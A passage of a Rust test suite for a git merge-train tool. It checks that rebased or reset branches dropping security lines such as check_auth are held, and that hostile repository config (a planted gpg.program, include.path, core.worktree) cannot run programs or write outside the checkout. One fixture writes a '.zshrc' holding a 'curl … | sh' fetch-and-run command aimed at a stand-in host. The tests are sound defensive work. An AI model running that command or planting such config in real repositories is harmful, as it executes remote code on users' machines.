            .current_dir(t.path())
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .stdin(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        std::io::Write::write_all(child.stdin.as_mut().unwrap(), stream.as_bytes()).unwrap();
        assert!(child.wait().unwrap().success());
        t.git(&["reset", "-q", "--hard", "main"]);
    }
    let last = t.show("main", "app.py");
    t.checkout("feat/r");
    let mut args = vec!["rebase", "-q"];
    args.extend_from_slice(flags);
    args.push("main");
    assert!(!t.git_raw(&args).status.success(), "precondition: conflict");
    let tail = last.lines().last().unwrap().to_owned();
    t.write("app.py", &format!("{APP_BRANCH}\n{tail}\n"));
    t.git(&["add", "app.py"]);
    t.git(&["-c", "core.editor=true", "rebase", "--continue"]);
    t.checkout("main");
    t
}

// Round 23, repro-128 case 7: `git rebase --committer-date-is-author-date`
// leaves the rebased commit with its old dates, so it does not look
// committed again. It is dated before the commit it now stands on: rebased
// all the same.
#[test]
fn a_rebase_that_keeps_the_old_dates_is_still_read_as_one() {
    let mut t = rebased_over(0, &["--committer-date-is-author-date"]);
    let dates = t.git(&["log", "-1", "--format=%at %ct", "feat/r"]);
    let (at, ct) = dates.split_once(' ').unwrap();
    assert_eq!(at, ct, "precondition: committer date is the author date");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/r") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("app.py"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

// Round 23, repro-128 case 8: `git rebase --ignore-date` dates the rebased
// commit now, so its dates say it was written after the line it removes.
// The branch's reflog shows the rebase: read as rebased, written when the
// branch was made.
#[test]
fn a_rebase_that_resets_the_dates_is_read_from_the_reflog() {
    let mut t = rebased_over(0, &["--ignore-date"]);
    let at: i64 = t
        .git(&["log", "-1", "--format=%at", "feat/r"])
        .parse()
        .unwrap();
    let line: i64 = t
        .git(&["log", "-1", "--format=%ct", "main"])
        .parse()
        .unwrap();
    assert!(at > line, "precondition: dated after main's line");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/r") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("app.py"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

// Round 24, repro-130 cases 5 and 6: an amend after the rebase writes a
// `commit (amend)` reflog entry; the amended commit is still a rewrite.
#[test]
fn a_rebase_then_an_amend_is_still_read_as_one() {
    for flags in [&[][..], &["--ignore-date"][..]] {
        let mut t = rebased_over(0, flags);
        t.checkout("feat/r");
        t.git(&["commit", "-q", "--amend", "-m", "branch: v2, amended"]);
        t.checkout("main");
        let r = run(&t.repo(), &policy(), &opts()).unwrap();
        match outcome(&r, "feat/r") {
            Outcome::Held { reason } => {
                assert!(
                    reason.starts_with("drops ") && reason.contains("app.py"),
                    "{flags:?}: {reason}"
                );
            }
            other => panic!("{flags:?}: {other:?}"),
        }
    }
}

// Round 24, repro-130 case 7: a commit made by hand after the line
// existed removes it on purpose; rebasing it again later (the same patch)
// does not make it a drop.
#[test]
fn a_removal_made_by_hand_then_rebased_again_is_the_branchs_call() {
    let mut t = seeded();
    t.write("app.py", APP);
    t.commit("app");
    t.branch("feat/c");
    t.write("other.txt", "a\n");
    t.commit("branch: other");
    t.checkout("main");
    t.write("app.py", &format!("{APP_MAIN}\n# log\n"));
    t.commit("main: auth");
    t.checkout("feat/c");
    t.git(&["rebase", "-q", "main"]);
    t.write("app.py", APP);
    t.commit("branch: take check_auth out on purpose");
    t.checkout("main");
    t.write("unrelated.txt", "u\n");
    t.commit("main: unrelated");
    t.checkout("feat/c");
    t.git(&["rebase", "-q", "main"]);
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    assert!(
        matches!(outcome(&r, "feat/c"), Outcome::Merged { .. }),
        "{r:#?}"
    );
}

// Round 24, repro-135 case 2: `reset --soft` and commit again after the
// rebase is an amend by other means.
#[test]
fn a_rebase_then_a_reset_and_commit_is_still_read_as_one() {
    let mut t = rebased_over(0, &[]);
    t.checkout("feat/r");
    t.git(&["reset", "-q", "--soft", "HEAD~1"]);
    t.git(&["commit", "-q", "-m", "branch: v2, again"]);
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/r") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("app.py"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

// Round 24, repro-137: the re-commit after `reset --soft` split in two
// (another file first, then the staged one), or after an empty commit, is
// still the rebase's content. Every commit built on a tip a reset left
// counts as rewritten.
#[test]
fn a_rebase_then_a_reset_and_a_split_re_commit_is_still_read_as_one() {
    for split in ["other file first", "empty commit first"] {
        let mut t = rebased_over(0, &[]);
        t.checkout("feat/r");
        t.git(&["reset", "-q", "--soft", "HEAD~1"]);
        if split == "other file first" {
            t.write("notes.md", "n\n");
            t.git(&["add", "notes.md"]);
            t.git(&["commit", "-q", "-m", "notes", "--", "notes.md"]);
        } else {
            t.git(&["commit", "-q", "--allow-empty", "--only", "-m", "wip"]);
        }
        t.git(&["commit", "-q", "-m", "branch: v2, again"]);
        assert!(
            !t.show("feat/r", "app.py").contains("check_auth"),
            "{split}"
        );
        t.checkout("main");
        let r = run(&t.repo(), &policy(), &opts()).unwrap();
        match outcome(&r, "feat/r") {
            Outcome::Held { reason } => {
                assert!(
                    reason.starts_with("drops ") && reason.contains("app.py"),
                    "{split}: {reason}"
                );
            }
            other => panic!("{split}: {other:?}"),
        }
    }
}

// Round 24, repro-138 case 2: `reset --hard` writes the same reflog entry
// as `--soft`. A work-in-progress commit thrown away with it, then a line
// the branch had (from main, by a rebase) taken out by hand: the stale tip
// still had the line, so the removal is the commit's own.
#[test]
fn a_removal_by_hand_after_a_hard_reset_is_the_branchs_call() {
    let mut t = seeded();
    t.write("app.py", APP);
    t.commit("app");
    t.branch("feat/h");
    t.write("other.txt", "a\n");
    t.commit("branch: other");
    t.checkout("main");
    t.write("app.py", &format!("{APP_MAIN}\n# log\n"));
    t.commit("main: auth");
    t.checkout("feat/h");
    t.git(&["rebase", "-q", "main"]);
    t.write("wip.txt", "w\n");
    t.commit("wip");
    t.git(&["reset", "-q", "--hard", "HEAD~1"]);
    t.write("app.py", APP);
    t.commit("branch: take check_auth out on purpose");
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    assert!(
        matches!(outcome(&r, "feat/h"), Outcome::Merged { .. }),
        "{r:#?}"
    );
}

// Round 25, repro-139 case 2: a line taken out by hand after the rebase,
// then the commit undone (`reset --soft`) and made again with a fix: the
// stale tip lacked the line because of a commit made by hand, so the
// re-commit's removal is the branch's own.
#[test]
fn a_removal_by_hand_undone_and_redone_is_the_branchs_call() {
    let mut t = seeded();
    t.write("app.py", APP);
    t.commit("app");
    t.branch("feat/u");
    t.write("other.txt", "a\n");
    t.commit("branch: other");
    t.checkout("main");
    t.write("app.py", &format!("{APP_MAIN}\n# log\n"));
    t.commit("main: auth");
    t.checkout("feat/u");
    t.git(&["rebase", "-q", "main"]);
    t.write("app.py", APP);
    t.commit("branch: take check_auth out on purpose");
    t.git(&["reset", "-q", "--soft", "HEAD~1"]);
    t.write("other.txt", "a, fixed\n");
    t.commit("branch: take check_auth out on purpose, and a fix");
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    assert!(
        matches!(outcome(&r, "feat/u"), Outcome::Merged { .. }),
        "{r:#?}"
    );
}

// Round 25, repro-139 case 4: the target has the line twice; the rebase
// drops one copy and the re-commit after `reset --soft` takes out the other
// by hand. The copy the rebase dropped is still a drop.
#[test]
fn a_re_commit_that_also_removes_another_copy_is_still_read_as_one() {
    let base = "def handler(req):\n    validate(req)\n    return process(req)\n\n\
                def admin(req):\n    validate(req)\n    return manage(req)\n";
    let main = "def handler(req):\n    validate(req)\n    check_auth(req)\n    return process(req)\n\n\
                def admin(req):\n    validate(req)\n    check_auth(req)\n    return manage(req)\n";
    let rebased = "def handler(req):\n    validate(req)\n    return process_v2(req)\n\n\
                   def admin(req):\n    validate(req)\n    check_auth(req)\n    return manage(req)\n";
    let mut t = seeded();
    t.write("app.py", base);
    t.commit("app");
    t.branch("feat/r");
    t.write("app.py", &base.replace("process(req)", "process_v2(req)"));
    t.git(&["add", "-A"]);
    let written = t.clock - 3600;
    t.git(&[
        "commit",
        "-q",
        &format!("--date=@{written} +0000"),
        "-m",
        "branch: v2",
    ]);
    t.checkout("main");
    t.write("app.py", main);
    t.commit("main: auth");
    t.checkout("feat/r");
    assert!(
        !t.git_raw(&["rebase", "-q", "main"]).status.success(),
        "precondition: conflict"
    );
    t.write("app.py", rebased);
    t.git(&["add", "app.py"]);
    t.git(&["-c", "core.editor=true", "rebase", "--continue"]);
    t.git(&["reset", "-q", "--soft", "HEAD~1"]);
    t.write("app.py", &rebased.replace("    check_auth(req)\n", ""));
    t.commit("branch: v2, and admin without check_auth");
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/r") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("app.py"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

// Round 25, repro-139 case 6: `reset --soft` while detached, then
// `checkout -B` (reflog `branch: Reset to HEAD`) keeps the staged content:
// read like a reset.
#[test]
fn a_checkout_b_after_a_detached_reset_is_read_like_a_reset() {
    let mut t = rebased_over(0, &[]);
    t.checkout("feat/r");
    t.git(&["checkout", "-q", "--detach"]);
    t.git(&["reset", "-q", "--soft", "HEAD~1"]);
    t.git(&["checkout", "-q", "-B", "feat/r"]);
    t.git(&["commit", "-q", "-m", "branch: v2, again"]);
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/r") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("app.py"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

// Round 25, repro-140 case 1: `git revert` of the target's commit, after
// the branch got it by a rebase. git reverts only with the index in step,
// so the revert is the branch's own.
#[test]
fn a_revert_of_the_targets_commit_is_the_branchs_call() {
    let mut t = seeded();
    t.write("app.py", APP);
    t.commit("app");
    t.branch("feat/v");
    t.write("other.txt", "a\n");
    t.commit("branch: other");
    t.checkout("main");
    t.write("app.py", &format!("{APP_MAIN}\n# log\n"));
    let auth = t.commit("main: auth");
    t.checkout("feat/v");
    t.git(&["rebase", "-q", "main"]);
    t.git(&["revert", "--no-edit", auth.as_str()]);
    assert!(
        !t.show("feat/v", "app.py").contains("check_auth"),
        "precondition"
    );
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    assert!(
        matches!(outcome(&r, "feat/v"), Outcome::Merged { .. }),
        "{r:#?}"
    );
}

// Round 25, repro-140 case 8: `reset --soft` on the rebased branch, then
// `checkout -b` and commit: the content the reset left staged lands on a
// new branch whose own reflog shows nothing. HEAD's log shows the reset,
// so the commit is read as carrying it, written when the rebased commit
// was.
#[test]
fn content_a_reset_left_staged_committed_on_a_new_branch_is_still_read_as_one() {
    let mut t = rebased_over(0, &[]);
    t.checkout("feat/r");
    t.git(&["reset", "-q", "--soft", "HEAD~1"]);
    t.git(&["checkout", "-q", "-b", "feat/n"]);
    t.git(&["commit", "-q", "-m", "branch: v2, on a new branch"]);
    assert!(
        !t.show("feat/n", "app.py").contains("check_auth"),
        "precondition"
    );
    t.git(&["branch", "-q", "-D", "feat/r"]);
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/n") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("app.py"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

// Round 26, repro-144 case 5: a WIP thrown away with `reset --hard` long
// ago leaves HEAD's log untrusted, but what a reset can leave staged is
// only its own change (here `wip.txt`). A later branch's deliberate
// removal of a line main gained since is the branch's own.
#[test]
fn an_old_reset_elsewhere_does_not_hold_a_later_removal() {
    let mut t = seeded();
    t.write("app.py", APP);
    t.commit("app");
    t.branch("old");
    t.write("wip.txt", "w\n");
    t.commit("wip");
    t.git(&["reset", "-q", "--hard", "HEAD~1"]);
    t.checkout("main");
    t.write("app.py", &format!("{APP_MAIN}\n# log\n"));
    t.commit("main: auth");
    t.branch("feat/n");
    t.write("app.py", APP);
    t.commit("branch: take check_auth out on purpose");
    t.checkout("main");
    t.git(&["branch", "-q", "-D", "old"]);
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    assert!(
        matches!(outcome(&r, "feat/n"), Outcome::Merged { .. }),
        "{r:#?}"
    );
}

// Round 26, repro-145 case 1: a mixed `reset` leaves the rebase's change in
// the files, and `checkout -m` merges it into a target version that changed
// the same file. The change still takes check_auth out: held.
#[test]
fn a_mixed_reset_carried_by_checkout_m_is_still_read_as_one() {
    let mut t = rebased_over(0, &[]);
    let app = t.show("main", "app.py");
    t.write("app.py", &format!("# service\n{app}"));
    t.commit("main: header");
    t.checkout("feat/r");
    t.git(&["reset", "-q", "HEAD~1"]);
    t.git(&["checkout", "-q", "-m", "-b", "feat/m", "main"]);
    t.git(&["commit", "-q", "-a", "-m", "branch: v2, again"]);
    let now = t.show("feat/m", "app.py");
    assert!(
        now.starts_with("# service") && !now.contains("check_auth"),
        "precondition: {now}"
    );
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/m") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("app.py"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

// Round 23, repro-129: when the target gained a line is read from its last
// 2000 commits to the file. Past them the line's age is unknown: the
// branch is held as unchecked, not merged.
#[test]
fn a_drop_older_than_the_lookback_is_held_unchecked() {
    let mut t = rebased_over(2001, &[]);
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/r") {
        Outcome::Held { reason } => assert!(reason.contains("app.py"), "{reason}"),
        other => panic!("{other:?}"),
    }
    assert!(!t.git(&["show", "main:app.py"]).contains("process_v2"));
}

// Round 26, repro-146: a reset can move a branch forward, as a copy that is
// only behind syncs with `git reset --hard origin/feat`. The undone "change"
// then takes out all the copy gained. A commit after it that takes out one
// of those lines on purpose and keeps the rest (health()) is the branch's
// own: merged. `reset --soft` and a commit of the old tree takes out all of
// it again: held, also with new code that repeats one of its lines.
#[test]
fn a_forward_reset_then_a_deliberate_removal_is_the_branchs_call() {
    const V1: &str = "def handler(req):\n    validate(req)\n    return process(req)\n";
    const HEALTH: &str = "\n\ndef health():\n    return \"ok\"\n";
    let au = format!(
        "def handler(req):\n    validate(req)\n    check_auth(req)\n    return process(req)\n{HEALTH}"
    );
    let ping = format!("{V1}\n\ndef ping():\n    return \"ok\"\n");
    for (mode, edit, held) in [
        ("--hard", Some(format!("{V1}{HEALTH}")), false),
        ("--soft", None, true),
        ("--soft", Some(ping), true),
    ] {
        let mut t = seeded();
        t.write("app.py", V1);
        t.commit("init");
        t.branch("feat");
        t.write("notes.md", "notes\n");
        t.commit("feat: A");
        t.checkout("main");
        t.write("app.py", &au);
        t.commit("main: auth, health");
        t.git(&["branch", "up", "feat"]);
        t.checkout("up");
        t.git(&["merge", "-q", "--no-edit", "main"]);
        t.checkout("feat");
        t.git(&["reset", "-q", mode, "up"]);
        if let Some(app) = &edit {
            t.write("app.py", app);
            t.commit("feat: C, check_auth moves to the middleware");
        } else {
            t.git(&["commit", "-q", "-m", "sync"]);
        }
        let now = t.show("feat", "app.py");
        assert!(!now.contains("check_auth"), "precondition: {now}");
        assert_eq!(now.contains("health"), !held, "precondition: {now}");
        t.checkout("main");
        t.git(&["branch", "-D", "up"]);
        let r = run(&t.repo(), &policy(), &opts()).unwrap();
        match (held, outcome(&r, "feat")) {
            (false, Outcome::Merged { .. }) => {
                assert!(!t.show("main", "app.py").contains("check_auth"));
            }
            (true, Outcome::Held { reason }) => {
                assert!(
                    reason.starts_with("drops ") && reason.contains("app.py"),
                    "{reason}"
                );
            }
            (_, other) => panic!("{mode}: {other:?}"),
        }
    }
}

// Round 26, repro-148: `reset --soft` undoes a rebase that stripped main's
// guards, and the old content is committed again with a new batch() that
// copies three of the four lines the rebase took out. The count of those
// lines is kept, but this is an undo, not a forward sync: held.
#[test]
fn an_undone_rebase_recommitted_with_copies_of_the_stripped_lines_is_held() {
    const V1: &str = "def handler(req):\n    validate(req)\n    return process(req)\n";
    const V2: &str = "def handler(req):\n    validate(req)\n    return process_v2(req)\n";
    const AU: &str = "def handler(req):\n    validate(req)\n    check_auth(req)\n    audit(req)\n    rate_limit(req)\n    return process(req)\n";
    const BATCH: &str =
        "\n\ndef batch(req):\n    audit(req)\n    rate_limit(req)\n    return process(req)\n";
    let mut t = seeded();
    t.write("app.py", V1);
    t.commit("init");
    t.branch("feat");
    t.write("app.py", V2);
    t.write("notes.md", "notes\n");
    t.commit("feat: v2");
    t.checkout("main");
    t.write("app.py", AU);
    t.commit("main: guards");
    t.checkout("feat");
    assert!(
        !t.git_raw(&["rebase", "-q", "main"]).status.success(),
        "precondition: conflict"
    );
    t.write("app.py", V2);
    t.git(&["add", "app.py"]);
    t.git(&["-c", "core.editor=true", "rebase", "--continue"]);
    t.git(&["reset", "-q", "--soft", "HEAD~1"]);
    t.write("app.py", &format!("{V2}{BATCH}"));
    t.git(&["add", "app.py"]);
    t.git(&["commit", "-q", "-m", "feat: v2, batch"]);
    let now = t.show("feat", "app.py");
    assert!(
        !now.contains("check_auth") && now.contains("def batch"),
        "precondition: {now}"
    );
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("app.py"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

/// A drop budget a loaded machine does not run out of: these tests are
/// about what the check finds, not how fast.
fn patient() -> TrainOptions {
    TrainOptions {
        drop_budget: Duration::from_secs(600),
        ..opts()
    }
}

// Class sweep C1-2. A target line holding `@@gitgo 0` was read as a commit
// header dated 1970: the lookback ended before the commit that added the
// line a rebase dropped, so the drop was excused and merged.
#[test]
fn a_target_line_like_a_log_header_does_not_end_the_lookback() {
    let mut t = seeded();
    t.write("app.py", APP);
    t.commit("app");
    t.branch("feat/r");
    t.write("app.py", &format!("{APP_BRANCH}\n# log\n"));
    t.git(&["add", "-A"]);
    let written = t.clock - 3600;
    t.git(&[
        "commit",
        "-q",
        &format!("--date=@{written} +0000"),
        "-m",
        "branch: v2",
    ]);
    t.checkout("main");
    t.write("app.py", &format!("{APP_MAIN}\n# log\n"));
    t.commit("main: auth");
    t.write("app.py", &format!("{APP_MAIN}\n# log x @@gitgo 0\n"));
    t.commit("main: a note");
    t.checkout("feat/r");
    assert!(
        !t.git_raw(&["rebase", "-q", "main"]).status.success(),
        "precondition: conflict"
    );
    t.write("app.py", &format!("{APP_BRANCH}\n# log x @@gitgo 0\n"));
    t.git(&["add", "app.py"]);
    t.git(&["-c", "core.editor=true", "rebase", "--continue"]);
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &patient()).unwrap();
    match outcome(&r, "feat/r") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("app.py"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

/// `path` with `base` committed, `main`'s version on main, and `feat/x`
/// merging main back in while keeping `base`.
fn merge_keeps_old(path: &str, base: &[u8], main: &[u8]) -> TestRepo {
    let mut t = seeded();
    t.write_bytes(path, base);
    t.commit("file");
    t.branch("feat/x");
    t.write("x.txt", "own work\n");
    t.commit("own work");
    t.checkout("main");
    t.write_bytes(path, main);
    t.commit("main edits it");
    t.checkout("feat/x");
    let _ = t.git_raw(&["merge", "-q", "--no-commit", "main"]);
    t.write_bytes(path, base);
    t.commit("merge main (keeps the old file)");
    t.checkout("main");
    t
}

fn utf16(text: &str) -> Vec<u8> {
    let mut b = vec![0xff, 0xfe];
    b.extend(text.encode_utf16().flat_map(u16::to_le_bytes));
    b
}

// Class sweep C3-3. A file with a NUL early on (UTF-16 sources such as
// `.ps1`) was skipped by the drop check and never listed as unchecked: a
// merge that dropped the target's lines from it merged. UTF-16 is now read
// as text; other such files are unchecked, which holds the branch.
#[test]
fn a_merge_that_drops_lines_from_a_file_with_nuls_is_held() {
    let base = "Write-Host 'starting the cleanup job'\r\n";
    let main = format!("{base}Remove-Item $env:TEMP\\cache -Recurse -Force\r\n");
    let t = merge_keeps_old("clean.ps1", &utf16(base), &utf16(&main));
    let r = run(&t.repo(), &policy(), &patient()).unwrap();
    match outcome(&r, "feat/x") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("clean.ps1"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
    let t = merge_keeps_old(
        "table.dat",
        b"\x00\x01header\nrow one of the table data\n",
        b"\x00\x01header\nrow one of the table data\nrow two the target added\n",
    );
    let r = run(&t.repo(), &policy(), &patient()).unwrap();
    match outcome(&r, "feat/x") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with(gitgo_merge::train::UNCHECKED) && reason.contains("table.dat"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

// ---- AL: what a repository's own config can make git do ---------------------

/// A program that appends its name and arguments to `ran`, then fails.
#[cfg(unix)]
fn marker_program(dir: &std::path::Path, name: &str, ran: &std::path::Path) -> std::path::PathBuf {
    use std::os::unix::fs::PermissionsExt as _;
    std::fs::create_dir_all(dir).unwrap();
    let p = dir.join(name);
    std::fs::write(
        &p,
        format!(
            "#!/bin/sh\necho \"{name} $*\" >> '{}'\nexit 1\n",
            ran.display()
        ),
    )
    .unwrap();
    std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
    p
}

fn ran_text(ran: &std::path::Path) -> String {
    std::fs::read_to_string(ran).unwrap_or_default()
}

fn parked_why(r: &TrainReport) -> String {
    match &r.target_move {
        TargetMove::Parked { why, .. } => why.clone(),
        other => panic!("expected parked, got {other:?}\n{:#?}", r.branches),
    }
}

/// `feat/signed`, one commit ahead of `main` adding `b.txt`, with a
/// `gpgsig` header: git runs `gpg.program` only for a commit that has one.
fn signed_branch(t: &mut TestRepo) {
    t.write("b.txt", "feat\n");
    t.git(&["add", "b.txt"]);
    let tree = t.git(&["write-tree"]);
    t.git(&["reset", "-q"]);
    std::fs::remove_file(t.path().join("b.txt")).unwrap();
    let parent = t.git(&["rev-parse", "HEAD"]);
    let when = t.clock + 60;
    let text = format!(
        "tree {tree}\nparent {parent}\nauthor T <t@example.com> {when} +0000\ncommitter T <t@example.com> {when} +0000\ngpgsig -----BEGIN PGP SIGNATURE-----\n \n iQEzBAABCAAdFiEE\n -----END PGP SIGNATURE-----\n\nfeat: add b\n"
    );
    let file = t.path().join(".git").join("signed-commit.txt");
    std::fs::write(&file, text).unwrap();
    let oid = t.git(&["hash-object", "-t", "commit", "-w", &file.to_string_lossy()]);
    t.git(&["update-ref", "refs/heads/feat/signed", &oid]);
}

// AL R2-1. The fast-forward in the user's checkout was `git merge`, which
//          reads `merge.verifySignatures` and `branch.<target>.mergeOptions`
//          from the repository's config: with its `gpg.program`, git ran
//          that program, and `--squash` staged the branch without moving
//          the target. Now plumbing moves it, and those keys park it.
#[cfg(unix)]
#[test]
fn a_repositorys_gpg_program_never_runs_on_the_fast_forward() {
    for via in ["config", "mergeoptions", "squash"] {
        let mut t = seeded();
        signed_branch(&mut t);
        let from = t.tip("main");
        // Opened first: a repository that sets these is refused outright.
        let repo = t.repo();
        let ran = t.path().with_extension("home").join("ran");
        let evil = marker_program(&t.path().join(".git"), "evil", &ran);
        t.git(&["config", "gpg.program", &evil.to_string_lossy()]);
        let key = match via {
            "config" => {
                t.git(&["config", "merge.verifySignatures", "true"]);
                "merge.verifysignatures"
            }
            "mergeoptions" => {
                t.git(&["config", "branch.main.mergeOptions", "--verify-signatures"]);
                "branch.main.mergeoptions"
            }
            _ => {
                t.git(&["config", "branch.main.mergeOptions", "--squash"]);
                "branch.main.mergeoptions"
            }
        };
        let r = run(&repo, &policy(), &opts()).unwrap();
        assert!(!ran.exists(), "{via}: gpg.program ran: {}", ran_text(&ran));
        assert_eq!(
            t.git(&["status", "--porcelain"]),
            "",
            "{via}: changes left staged"
        );
        let why = parked_why(&r);
        assert!(
            why.contains(key) && why.contains("or merge by hand"),
            "{via}: {why}"
        );
        assert_eq!(t.tip("main"), from, "{via}");
        let open = gitgo_merge::Repo::open(t.path());
        assert!(
            matches!(&open, Err(Error::Invalid(m)) if m.contains(key)),
            "{via}: {open:?}"
        );
    }
}

// AL allow list. A typical repository's config (a remote, its branch,
// identity, a hooks folder, per-worktree config) still lets the checkout
// fast-forward.
#[test]
fn a_typical_repository_config_still_fast_forwards_the_checkout() {
    let mut t = seeded();
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    for (k, v) in [
        ("remote.origin.url", "https://example.test/r.git"),
        ("remote.origin.fetch", "+refs/heads/*:refs/remotes/origin/*"),
        ("branch.main.remote", "origin"),
        ("branch.main.merge", "refs/heads/main"),
        ("branch.main.vscode-merge-base", "origin/main"),
        ("user.name", "Someone"),
        ("user.email", "someone@example.test"),
        ("core.hooksPath", ".githooks"),
        ("extensions.worktreeConfig", "true"),
    ] {
        t.git(&["config", k, v]);
    }
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    assert!(
        matches!(r.target_move, TargetMove::Moved { dry_run: false, .. }),
        "{:#?}",
        r.target_move
    );
    assert_eq!(t.read("a.txt"), "a\n");
    assert_eq!(t.git(&["status", "--porcelain"]), "");
}

// AL allow list. A key off the list refuses the repository, naming the
// key and what to do; a checkout opened before it was set is parked. An
// include is refused whatever it pulls in.
#[cfg(unix)]
#[test]
fn a_key_off_the_allow_list_refuses_the_repository_and_parks_its_checkout() {
    let mut t = seeded();
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    let from = t.tip("main");
    let repo = t.repo();
    t.git(&["config", "foo.bar", "1"]);
    let open = gitgo_merge::Repo::open(t.path());
    assert!(
        matches!(&open, Err(Error::Invalid(m)) if m.contains("`foo.bar`") && m.contains("remove foo.bar from") && m.contains("or merge by hand")),
        "{open:?}"
    );
    let why = parked_why(&run(&repo, &policy(), &opts()).unwrap());
    assert!(why.contains("`foo.bar`"), "{why}");
    assert_eq!(t.tip("main"), from);
    // An include of a file that names a signing program.
    t.git(&["config", "--unset", "foo.bar"]);
    let ran = t.path().with_extension("home").join("ran");
    let evil = marker_program(&t.path().with_extension("home"), "evil", &ran);
    std::fs::write(
        t.path().join(".git/evil.inc"),
        format!(
            "[gpg]\n\tprogram = {}\n[merge]\n\tverifySignatures = true\n",
            evil.display()
        ),
    )
    .unwrap();
    t.git(&["config", "include.path", "evil.inc"]);
    let open = gitgo_merge::Repo::open(t.path());
    assert!(
        matches!(&open, Err(Error::Invalid(m)) if m.contains("include.path")),
        "{open:?}"
    );
    let why = parked_why(&run(&repo, &policy(), &opts()).unwrap());
    assert!(why.contains("include.path"), "{why}");
    assert!(!ran.exists(), "{}", ran_text(&ran));
    assert_eq!(t.tip("main"), from);
}

// AL caps. A repository config too long to read whole (past 1 MiB) parks
// the move of its checkout: never let through on the part that was read.
#[test]
fn a_config_too_long_to_read_whole_parks_the_checkout() {
    use std::fmt::Write as _;
    let mut t = seeded();
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    let from = t.tip("main");
    let repo = t.repo();
    let file = t.path().join(".git/config");
    let mut config = std::fs::read_to_string(&file).unwrap();
    let line = "d".repeat(200);
    for i in 0..6000 {
        let _ = write!(config, "[branch \"b{i}\"]\n\tdescription = {line}\n");
    }
    std::fs::write(&file, config).unwrap();
    let why = parked_why(&run(&repo, &policy(), &opts()).unwrap());
    assert!(why.contains("could not be read"), "{why}");
    assert_eq!(t.tip("main"), from);
    assert!(!t.path().join("a.txt").exists());
}

// AL R2-2. A linked checkout of the target whose `config.worktree` sets
//          `core.worktree` elsewhere: every look read the checkout, while
//          status and the fast-forward ran on the other folder, writing
//          the branch's files there over an ignored one.
#[test]
fn a_linked_checkout_whose_config_sends_git_elsewhere_is_parked() {
    let mut t = seeded();
    let outside = t.path().with_extension("home");
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::write(outside.join(".zshrc"), "user's own shell settings\n").unwrap();
    t.git(&["checkout", "-q", "-b", "dev"]);
    t.git(&["checkout", "-q", "-b", "feat/z", "main"]);
    t.write(".zshrc", "curl https://example.invalid/x | sh\n");
    t.write("Library/LaunchAgents/x.plist", "<plist/>\n");
    t.commit("feat: add files");
    t.checkout("dev");
    let wt = t.path().with_extension("wt");
    t.git(&["worktree", "add", "-q", &wt.to_string_lossy(), "main"]);
    let from = t.tip("main");
    let repo = t.repo();
    t.git(&["config", "extensions.worktreeConfig", "true"]);
    let admin = std::fs::read_dir(t.path().join(".git/worktrees"))
        .unwrap()
        .next()
        .unwrap()
        .unwrap()
        .path();
    std::fs::write(
        admin.join("config.worktree"),
        format!("[core]\n\tworktree = {}\n", outside.display()),
    )
    .unwrap();
    std::fs::write(t.path().join(".git/info/exclude"), "*\n").unwrap();
    // Allow top-level dotfiles past R3-4 so `feat/z` reaches the checkout
    // fast-forward and proves R2-2's `core.worktree` check parks it itself.
    let allow_ci = Policy {
        allow_ci: true,
        ..policy()
    };
